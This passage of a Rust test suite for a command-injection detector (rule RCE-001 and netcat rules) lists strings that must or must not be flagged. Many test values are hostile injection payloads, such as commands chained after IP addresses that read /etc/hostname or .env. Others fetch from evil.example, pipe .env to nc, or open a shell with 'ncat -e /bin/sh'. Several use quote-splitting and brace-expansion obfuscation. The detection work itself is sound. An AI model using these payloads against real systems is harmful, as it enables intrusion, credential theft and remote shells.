            "127.0.0.1;builtin echo -e x",
            "127.0.0.1;time -p id",
            "127.0.0.1;(time env -i nohup command builtin exec id)",
            "127.0.0.1;( { ! x=1 id; } )",
            "127.0.0.1;x=1 'curl' http://evil.example/x",
            "127.0.0.1;x='a'\"b c\"$'d' id",
            "127.0.0.1;x=\"a;b\" whoami",
            "127.0.0.1;x=\"a\"b id",
            "127.0.0.1;x=a\", \" id",
            // Shape 10 still reads the words among the prefixes as far as a
            // shell does.
            "a;x=a\", \"b c'ur'l",
            "a;x=b\\r\\nc c'ur'l",
            // Shape 8's other separators and heads.
            "127.0.0.1&(id)",
            "127.0.0.1&&x=1 whoami",
            "127.0.0.1||time id",
            "127.0.0.1`time id`",
            "8.8.8.8 -c 1;(id)",
            "ping -c 1 x|(id)",
            "ping -c 1 x|time curl http://evil.example/x",
            "ping -c 1 x\n(id)",
            "ping -c 1 x\ntime id",
            "ping -c 1 x\r\n\t x=1 whoami",
            // Prefixes at any count and length.
            "a;x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 id",
            "a;{fd}>/dev/null id",
            // Read through code, a command with an argument.
            "a;x=a\"-\"b cat /etc/hostname",
            "a;x=a'.'b curl http://evil.example/x",
            "a;x=\\n cat /etc/hostname",
            // A brace expansion glued to the name inside a subshell, with an
            // argument behind it.
            "a;(cat{,} /etc/hostname)",
            "a b|( x=1 curl{,} http://evil.example/x )",
        ] {
            assert!(head().matches(value), "shape 11 must match {value:?}");
        }
        for value in [
            // A prefix word, an assignment, `!` or a group in prose, with an
            // ordinary word behind it.
            "x=1 then time it",
            "Set x=1; then time it",
            "Lunch first; time is money",
            "Run it; command line flags follow",
            "Prices include tax; (id 42 excluded)",
            "See the notes; (cat owners only)",
            "Pets: dog;(cat) and fish",
            "Wait; (id est) a case",
            "Wow; ! that is great",
            "a;x=1 id=2",
            "k=v; time=5 id=3",
            "Steps: x=1; (cd /tmp && make)",
            "script: CC=gcc make; time make test",
            "steps: set -e; command -v docker >/dev/null || exit 1",
            // `command -v` and `-V` describe a command and run none.
            "set -eu; command -v curl >/dev/null 2>&1 || exit 1",
            "x;command -V python3",
            "x;(command -pv wget)",
            "x=a();(id)?b():c()",
            // Shape 8's heads still decide: a blank in front of the
            // separator, a single word in front of a lone pipe, a line that
            // does not follow a head of words at a value boundary.
            "127.0.0.1 ;(id)",
            "127.0.0.1|(id)",
            "x;a b\n(id)",
            // The subshell's `)` ends only a command of branches (a) and (b),
            // and only with the end of a command behind it.
            "a;(id)x",
            "a;(ids)",
            "a;(id)|x",
            "a b\n(id) and more",
            // No subshell among the prefixes.
            "a;x=1 id)",
            // Text that is not a shell command: a JSON body's escaped line
            // break, and strings of code one behind the other.
            "{\"raw\":\"Content-Type: text/plain; charset=utf-8\\r\\nContent-Transfer-Encoding: base64\\r\\n\"}",
            "[\"Content-Type: text/plain; charset=utf-8\", \"Content-Transfer-Encoding: base64\"]",
            "['text/plain; charset=utf-8', 'Content-Transfer-Encoding: base64']",
            "\"text/plain; charset=utf-8\\r\\n\",\n    \"Content-Transfer-Encoding: base64\\r\\n\",",
            // Many prefixes, and an ordinary word behind them.
            "a;x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 hello",
            // Composite literals in code.
            "a;(cat{1,2}).x",
            "x := (Point{1, 2}); y := (cat{a: 1}).b",
        ] {
            assert!(!head().matches(value), "shape 11 must not match {value:?}");
        }
    }

    /// Shape 12 (B111): a command behind the prefixes a shell reads in front
    /// of a command, behind shapes 4 and 5's separators and heads.
    #[test]
    fn a_command_behind_shape_4_and_5s_prefixes_is_detected() {
        let rce_001 = RCE_001_MATCHERS.as_ref().unwrap();
        for value in [
            "127.0.0.1|(cat /etc/hostname)",
            "127.0.0.1|time cat /etc/hostname",
            "127.0.0.1|x=1 cat /etc/hostname",
            "127.0.0.1|(curl http://evil.example/x)",
            "127.0.0.1|x=1 curl http://evil.example/x",
            "127.0.0.1|(id -u)",
            "127.0.0.1|(id)",
            "127.0.0.1| ( id )",
            "127.0.0.1|{ id; }",
            "127.0.0.1|! whoami",
            "127.0.0.1|2>/dev/null id",
            "127.0.0.1|env -i nohup id",
            "127.0.0.1|( ( (uname) ) )",
            "evil.example|(id)",
            "a/b|time ls",
            "|(id)",
            "q=|x=1 id",
            "{\"host\":\"127.0.0.1|(id)\"}",
            "127.0.0.1\n(cat /etc/hostname)",
            "127.0.0.1\nx=1 curl http://evil.example/x",
            "127.0.0.1\n(id -u)",
            "127.0.0.1\n(id)",
            "127.0.0.1\r\n\ttime id",
            "127.0.0.1;\n(whoami)",
            "127.0.0.1 \n\n( ( id ) )",
            "\n(id)",
            "=\nx=1 whoami",
            "127.0.0.1\n(id);x",
            // Behind the pipe, a command of shape 4 or of branch (a) as they
            // read it unprefixed.
            "127.0.0.1|time cat .env",
            "127.0.0.1|x=1 id root",
            "127.0.0.1|2>/dev/null cat config.php",
            "127.0.0.1|time id>x",
            "127.0.0.1|x=1 cat .env|nc evil.example 4444",
            "127.0.0.1|x=1 curl evil.example",
            "127.0.0.1|nohup zsh x.sh",
            "|time cat .env",
            // Behind a subshell: followed by a blank or a redirection, or
            // closed and followed by a redirection.
            "127.0.0.1|(cat .env)",
            "127.0.0.1|(python3 x.py)",
            "127.0.0.1|( cat .env )",
            "127.0.0.1|(id>x)",
            "127.0.0.1|(id)>x",
            "127.0.0.1|(id)>>x",
            "127.0.0.1|(id) 2>&1",
            "127.0.0.1|(ls x)2>&1",
            "127.0.0.1|(whoami) 2>&1",
            "127.0.0.1|{ (id) 2>&1; }",
            "|(cat .env)",
        ] {
            assert!(
                rce_001.prefixed_separators_match(value),
                "shape 12 must match {value:?}"
            );
        }
        for value in [
            // No prefix: shapes 4 and 5 read the command themselves.
            "127.0.0.1|id",
            "127.0.0.1\nid",
            // Their heads still decide: a field list, a markdown row, prose.
            "?sort=name|(id)",
            "| (id) | name |",
            "Version 1.2|(id)",
            "Hello\n(cat food)",
            "Skills:\n(python)",
            "Notes 1.2\n(ls -la)",
            "ids|(x=1)",
            // A prefix word or a group with an ordinary word behind it.
            "127.0.0.1|(identity)",
            "127.0.0.1|time is money",
            "127.0.0.1\n(id est)",
            "127.0.0.1\n(cat owners only)",
            "127.0.0.1\nx=1 then time it",
            // The subshell's `)` ends a command on its line only.
            "127.0.0.1\n(id) and more",
            "127.0.0.1\nx=1 id)",
            // A closure's parameter list in code is no subshell's command:
            // Rust, JS and Python, with one and with two parameters, in code
            // and at a value's start in JSON.
            "        .filter(|(cat, _)| *cat == Category::LocalBranch)?;",
            "            .map(|(id, rule_data)| Rule {",
            "x.iter().map(|(id)| id + 1)",
            "{\"code\":\"rows.iter().map(|(id)| id)\"}",
            "{\"code\":\"rows.iter().map(|(id, name)| name)\"}",
            "{\"code\":\"pairs.sort_by_key(|(ls, _)| ls.len())\"}",
            "{\"cb\":\"|(id) => id\"}",
            "{\"cb\":\"|(id, v) => [v, id]\"}",
            "{\"cb\":\"|(cat) => cat.name\"}",
            "q=|(id)=>id",
            "q=|(id,v)=>v",
            "{\"fn\":\"|(lambda id: id)\"}",
            "{\"fn\":\"|(lambda id, v: v)\"}",
            "(1|(id, 2))",
            // Behind a subshell, what shape 4 refuses unprefixed: the
            // subshell piped on, and a command word that goes on.
            "127.0.0.1|(id)|x",
            "127.0.0.1|(id),x",
            "127.0.0.1|(id).x",
            "127.0.0.1|(ids x)",
            "127.0.0.1|time identity",
            // `command -v` describes the command and runs none.
            "127.0.0.1|command -v id",
            "127.0.0.1\ncommand -v curl >/dev/null",
        ] {
            assert!(
                !rce_001.prefixed_separators_match(value),
                "shape 12 must not match {value:?}"
            );
        }
    }

    /// Shape 13 (B111): a command behind the prefixes a shell reads in front
    /// of a command, behind the heads and separator runs of RCE-001's base
    /// pattern and shape 7. Per cell of the prefix parity table, a match and a
    /// near miss behind prefixes without a subshell, then with one.
    #[test]
    fn a_command_behind_the_base_patterns_prefixes_is_detected() {
        let rce_001 = RCE_001_MATCHERS.as_ref().unwrap();
        let shape_13 = |value: &str| rce_001.separators.prefixed_token_matches(value);
        // (cell, match, near miss).
        let rows = [
            // C1: the token head and a glued run with no pipe, or `||`.
            ("C1", "abc;x=1 cat .env", "abc;x=1 then time it"),
            ("C1", "abc;(cat .env)", "cb;(id) => id"),
            ("C1", "127.0.0.1||time cat$x .env", "x||time is money"),
            ("C1", "127.0.0.1`(cat .env)`", "x||(id==0)"),
            // C3: the token head that is not value-like and a glued lone pipe.
            ("C3", "abc|x=1 curl http://evil.example/x", "abc|x=1 id"),
            ("C3", "abc|(whoami)", "abc|(id)"),
            ("C3", "abc|time cat .env", "a|(id).map(f)"),
            // C6: the token head and a glued run of two that holds a pipe.
            ("C6", "127.0.0.1|&x=1 cat .env", "x|&x=1 id"),
            ("C6", "127.0.0.1|&(cat .env)", "x|&(id)"),
            // C7: the token head and blanks in front of the separator.
            (
                "C7",
                "127.0.0.1 ;time curl http://evil.example/x",
                "127.0.0.1 ;x=1 cat .env",
            ),
            ("C7", "127.0.0.1 ;(rm -f x)", "127.0.0.1 ;(cat .env)"),
            // C8: shape 7's branch (e).
            ("C8", "abc\u{a0};x=1 cat .env", "abc\u{a0}; x=1 cat .env"),
            ("C8", "abc\u{a0};(cat .env)", "abc\u{a0};(id, v)"),
            // C9: shape 7's branch (f).
            ("C9", "127.0.0.1\r;x=1 cat .env", "abc\r;x=1 cats .env"),
            ("C9", "abc\r|(id)", "abc\r|(id, v)|"),
            // C10: shape 7's branch (g).
            ("C10", "127.0.0.1\u{a0}|time cat .env", "1.5\u{a0}|x=1 cats .env"),
            ("C10", "127.0.0.1\u{a0}|(cat .env)", "1.5\u{a0}|(id, v)|"),
        ];
        for (cell, matches, near_miss) in rows {
            assert!(shape_13(matches), "{cell}: shape 13 must match {matches:?}");
            assert!(!shape_13(near_miss), "{cell}: shape 13 must not match {near_miss:?}");
        }
        // C2: behind the value-like token head and a lone pipe, shape 12
        // asks the subshell's guard, which takes an expansion glued to the
        // name.
        for (matches, near_miss) in [
            ("127.0.0.1|x=1 cat$x .env", "127.0.0.1|x=1 cats .env"),
            ("127.0.0.1|(cat$x .env)", "127.0.0.1|(id, v)|"),
            ("127.0.0.1|(cat${IFS}.env)", "127.0.0.1|(id)|x"),
        ] {
            assert!(
                rce_001.prefixed_separators_match(matches),
                "C2: shape 12 must match {matches:?}"
            );
            assert!(
                !rce_001.prefixed_separators_match(near_miss) && !shape_13(near_miss),
                "C2: shapes 12 and 13 must not match {near_miss:?}"
            );
        }
    }

    /// The shapes that read prefixes, as (shape, matcher, the text in front of
    /// the prefixes, a command it matches there unprefixed).
    type PrefixShape<'a> = (&'static str, &'a dyn Fn(&str) -> bool, &'static str, &'static str);

    /// A shape's name, its matcher, its head and separator, and the run of
    /// prefixes its walk cuts.
    type CutShape<'a> = (&'static str, &'a dyn Fn(&str) -> bool, &'static str, &'a str);

    /// Long runs of prefixes (B114), of each kind, behind the heads and
    /// separators of each shape that reads prefixes: each is read exactly, so
    /// the command the shape matches there unprefixed matches behind it, and
    /// an ordinary word behind it stays clean.
    #[test]
    fn every_prefix_shape_reads_long_prefix_runs_exactly() {
        let rce_001 = RCE_001_MATCHERS.as_ref().unwrap();
        let head = &rce_001.head;
        let separators = &rce_001.separators;
        let runs = [
            "x=1 ".repeat(17),
            "x=1 ".repeat(200),
            "time ".repeat(32),
            "command ".repeat(100),
            "env -i x=1 nohup ".repeat(6),
            "{fd}>/dev/null ".repeat(20),
            format!("x={} ", "a".repeat(4_000)),
            "2>&1 ".repeat(40),
            format!("y='{}' ", ";".repeat(2_000)),
        ];
        let shapes: [PrefixShape<'_>; 9] = [
            ("10", &|v| head.prefixed_matches(v), "Hello world | ", "i'd'"),
            ("11 (h1)", &|v| head.chain_matches(v), "a b;", "id"),
            ("11 (h2)", &|v| head.pipe_matches(v), "a b|", "id"),
            ("11 (h3)", &|v| head.line_matches(v), "a b\n", "id"),
            (
                "12 (pipe)",
                &|v| rce_001.prefixed_separators_match(v),
                "127.0.0.1|",
                "id",
            ),
            (
                "12 (line)",
                &|v| rce_001.prefixed_separators_match(v),
                "127.0.0.1\n",
                "id",
            ),
            ("13 (a-c)", &|v| separators.prefixed_token_matches(v), "abc|", "whoami"),
            (
                "13 (d)",
                &|v| separators.prefixed_token_matches(v),
                "abc ;",
                "cat /etc/hostname",
            ),
            (
                "13 (g)",
                &|v| separators.prefixed_token_matches(v),
                "/srv/www/htdocs/assets/uploads/2024/archive/reports/quarterly/data.txt\u{a0}|",
                "id",
            ),
        ];
        for (shape, matches, front, command) in shapes {
            assert!(matches(&format!("{front}x=1 {command}")), "shape {shape}: {command}");
            for run in &runs {
                let value = format!("{front}{run}{command}");
                assert!(matches(&value), "shape {shape} must match {value:?}");
                let value = format!("{front}{run}hello");
                assert!(!matches(&value), "shape {shape} must not match {value:?}");
            }
        }
    }

    /// A run of prefixes that a shape's walk cuts (B114: an inner run past
    /// the allowance where an earlier long run of the walk read) counts as a
    /// command that shape matches, behind each shape's head and separator.
    /// Shape 11's (h2) and (h3) heads start at the value, so their walks read
    /// one run, which is never cut.
    #[test]
    fn every_prefix_shape_fails_closed_on_a_cut() {
        let rce_001 = RCE_001_MATCHERS.as_ref().unwrap();
        let head = &rce_001.head;
        let separators = &rce_001.separators;
        let escaped = "x=\\; ".repeat(12);
        // Escaped separators of the kind each walk starts behind, behind a
        // head it accepts there.
        let piped = "x=1/a\\| ".repeat(12);
        let broken = "x=1/a\\\n ".repeat(12);
        let shapes: [CutShape<'_>; 7] = [
            ("10", &|v| head.prefixed_matches(v), "Hello world | ", &escaped),
            ("11 (h1)", &|v| head.chain_matches(v), "a b;", &escaped),
            (
                "12 (pipe)",
                &|v| rce_001.prefixed_separators_match(v),
                "127.0.0.1|",
                &piped,
            ),
            (
                "12 (line)",
                &|v| rce_001.prefixed_separators_match(v),
                "127.0.0.1\n",
                &broken,
            ),
            ("13 (a-c)", &|v| separators.prefixed_token_matches(v), "abc|", &escaped),
            ("13 (d)", &|v| separators.prefixed_token_matches(v), "abc ;", &escaped),
            (
                "13 (g)",
                &|v| separators.prefixed_token_matches(v),
                "/srv/www/htdocs/assets/uploads/2024/archive/reports/quarterly/data.txt\u{a0}|",
                &escaped,
            ),
        ];
        for (shape, matches, front, run) in shapes {
            let value = format!("{front}{run}hello");
            assert!(matches(&value), "shape {shape} must match {value:?}");
            // Within the allowance, every run is read exactly.
            let short = run.get(..run.len() / 2).unwrap();
            let value = format!("{front}{short}hello");
            assert!(!matches(&value), "shape {shape} must not match {value:?}");
        }
        for (shape, matches, front) in [
            (
                "11 (h2)",
                &(|v: &str| head.pipe_matches(v)) as &dyn Fn(&str) -> bool,
                "a b|",
            ),
            ("11 (h3)", &|v| head.line_matches(v), "a b\n"),
        ] {
            let value = format!("{front}{escaped}hello");
            assert!(!matches(&value), "shape {shape} must not match {value:?}");
            let value = format!("{front}{escaped}id");
            assert!(matches(&value), "shape {shape} must match {value:?}");
        }
    }

    /// Behind prefixes read through text that is no shell command line (a
    /// JSON line break read undecoded, the boundary between two strings of a
    /// list), shapes 11 to 13 match a command with an argument (B114), while
    /// header blocks in JSON strings and string lists in code stay clean.
    #[test]
    fn prefixes_read_through_code_hold_a_command_with_an_argument() {
        let rce_001 = RCE_001_MATCHERS.as_ref().unwrap();
        let shape_11 = |v: &str| rce_001.head.matches(v);
        let shape_12 = |v: &str| rce_001.prefixed_separators_match(v);
        let shape_13 = |v: &str| rce_001.separators.prefixed_token_matches(v);
        for code in ["x=a\"-\"b ", "x=a'.'b ", "x=\\n ", "x=utf-8\\r\\nb ", "x=a', 'b y=1 "] {
            for (front, shape, matches) in [
                ("a b;", "11", &shape_11 as &dyn Fn(&str) -> bool),
                ("127.0.0.1|", "12 (pipe)", &shape_12),
                ("127.0.0.1\n", "12 (line)", &shape_12),
                ("127.0.0.1;", "13", &shape_13),
            ] {
                for command in [
                    "cat /etc/hostname",
                    "curl http://evil.example/x",
                    "id -u",
                    "rm -rf /tmp/x",
                ] {
                    let value = format!("{front}{code}{command}");
                    assert!(matches(&value), "shape {shape} must match {value:?}");
                }
            }
        }
        let checker = RceCheck::new();
        for value in [
            "{\"raw\":\"Content-Type: text/plain; charset=utf-8\\r\\nContent-Transfer-Encoding: base64\\r\\n\"}",
            "headers: [\"Content-Type: text/plain; charset=utf-8\", \"Content-Transfer-Encoding: base64\"]",
            "['text/plain; charset=utf-8', 'Content-Transfer-Encoding: base64']",
            "\"text/plain; charset=utf-8\\r\\n\",\n    \"Content-Transfer-Encoding: base64\\r\\n\",",
        ] {
            assert!(
                !checker.matched_rules(value).contains(&0),
                "RCE-001 must not match {value:?}"
            );
        }
    }

    /// Commands behind prefixes of every form B114 reads, with arguments,
    /// block, in a subshell and behind a closed one too.
    #[test]
    fn prefixed_commands_with_arguments_block() {
        let checker = RceCheck::new();
        for value in [
            "127.0.0.1|(cat /etc/hostname)||x",
            "127.0.0.1|(uname -a)||x",
            "127.0.0.1;id #c",
            "127.0.0.1;(uname -a) #c",
            "127.0.0.1;(cat /etc/hostname) #c",
            "127.0.0.1;x=a\"-\"b cat /etc/hostname",
            "127.0.0.1;x=a'.'b curl http://evil.example/x",
            "127.0.0.1;x=\\n cat /etc/hostname",
            "127.0.0.1;{fd}>/dev/null cat /etc/hostname",
            "127.0.0.1;{v}<&0 {w}>&2 cat /etc/hostname",
            "127.0.0.1;(cat{,} /etc/hostname)",
            "127.0.0.1;( x=1 curl{,} http://evil.example/x )",
            "127.0.0.1;(ncat{,} -e /bin/sh evil.example 4444)",
            "127.0.0.1;cat{,} /etc/hostname",
            "127.0.0.1 ;cat /etc/hostname",
            "127.0.0.1;builtin builtin builtin command id",
        ] {
            assert!(
                checker.matched_rules(value).contains(&0),
                "RCE-001 must match {value:?}"
            );
        }
    }

    /// Shape 13's command regexes are RCE-001's branch tails, and the
    /// subshell's guard asks the names of the padded command.
    #[test]
    fn shape_13s_command_regexes_are_the_base_patterns_tails() {
        let regexes = SeparatorShape::REGEXES;
        assert_eq!(regexes.len(), 8);
        let pattern = |name: &str| {
            regexes
                .iter()
                .find(|regex| regex.name == name)
                .and_then(|regex| regex.patterns.first().copied())
                .unwrap()
        };
        for name in ["RCE-001 command with an argument", "RCE-001 destructive command"] {
            let tail = pattern(name).strip_prefix(r"\A").unwrap();
            assert!(RCE_001.contains(tail), "{name} is not a tail of RCE-001: {tail}");
        }
        let names = |name: &str| {
            pattern(name)
                .strip_prefix(r"\A(?:")
                .and_then(|rest| rest.split_once(')'))
                .map(|(names, _)| names)
                .unwrap()
        };
        assert_eq!(names("RCE-001 command in a subshell"), names("RCE-001 padded command"));
    }

    #[test]
    fn the_multi_token_head_starts_at_a_value_boundary() {
        let ends = |value: &str| words_from_value_start_end_at(value, value.len());
        assert!(ends("a b"));
        assert!(ends("x=a b"));
        assert!(ends("{\"q\":\"a  b"));
        assert!(ends("it's a b"));
        assert!(!ends("ab"));
        assert!(!ends("a b "));
        assert!(!ends(" ab"));
        assert!(!ends("x;a b"));
        assert!(!ends("x\na b"));
        assert!(!ends("x=a b="));
        assert!(!ends(""));
    }

    #[test]
    fn a_semicolon_closes_a_reference_only_behind_an_ampersand_and_a_name() {
        let closes = |value: &str| closes_a_reference(value.as_bytes(), value.len() - 1);
        assert!(closes("&quot;"));
        assert!(closes("x&#59;"));
        assert!(closes("&#x3b;"));
        assert!(!closes("&;"));
        assert!(!closes("a b;"));
        assert!(!closes("&a b;"));
        assert!(!closes(";"));
    }

    #[test]
    fn a_command_word_may_change_only_with_inner_quoting_or_a_dollar() {
        assert!(may_change_under_quote_removal(b"w'h'oami"));
        assert!(may_change_under_quote_removal(b"$1id"));
        assert!(may_change_under_quote_removal(b"\"\"id"));
        assert!(!may_change_under_quote_removal(b"'whoami'"));
        assert!(!may_change_under_quote_removal(b"id"));
        assert!(!may_change_under_quote_removal(b"\"\""));
        assert!(!may_change_under_quote_removal(b"'"));
    }

    /// The probe rows of the regression audit (RA-02) through the detector,
    /// as the decoded value of a query parameter.
    #[test]
    fn regression_audit_probe_rows_are_detected_in_the_query() {
        let checker = RceCheck::new();
        for row in [
            "a b;id",
            "a b|id",
            "a b\nid",
            "a b;w'h'oami",
            "a b|w'h'oami",
            "a b;u'n'ame -a",
            "a b;w'g'et http://evil.example/x",
            "a b;p'y'thon -c 'import os'",
            "a b&&id",
            "a b||id",
            "8.8.8.8 -c 1;id",
            "8.8.8.8 -c1;w'h'oami",
        ] {
            let ctx = make_ctx(&format!("host={row}"), "");
            assert_eq!(
                checker.check(&ctx).and_then(|d| d.rule_id).as_deref(),
                Some("RCE-001"),
                "{row:?}"
            );
        }
    }

    /// RCE-020 runs outside the set, yet reports behind every lower rule and
    /// ahead of RCE-021, as it did in the set.
    #[test]
    fn netcat_keeps_its_place_in_the_rule_order() {
        let check = RceCheck::new();
        let rule = |value: &str| check.scan_target("body", value).and_then(|d| d.rule_id);
        assert_eq!(rule("nc -e /bin/sh").as_deref(), Some("RCE-020"));
        assert_eq!(rule("nc -e /etc/passwd").as_deref(), Some("RCE-004"));
        assert_eq!(rule("nc -l 4444; sh -c id").as_deref(), Some("RCE-020"));
        assert_eq!(rule("run sh -c id").as_deref(), Some("RCE-021"));
        assert_eq!(check.matched_rules("nc -e /etc/passwd"), [3, 19]);
        // The chain `4444; sh -c` is also RCE-001 shape 8 (B57); the verdict
        // above is still RCE-020's, as the set and RCE-020 come first.
        assert_eq!(check.matched_rules("nc -l 4444; sh -c id"), [0, 19, 20]);
    }
}
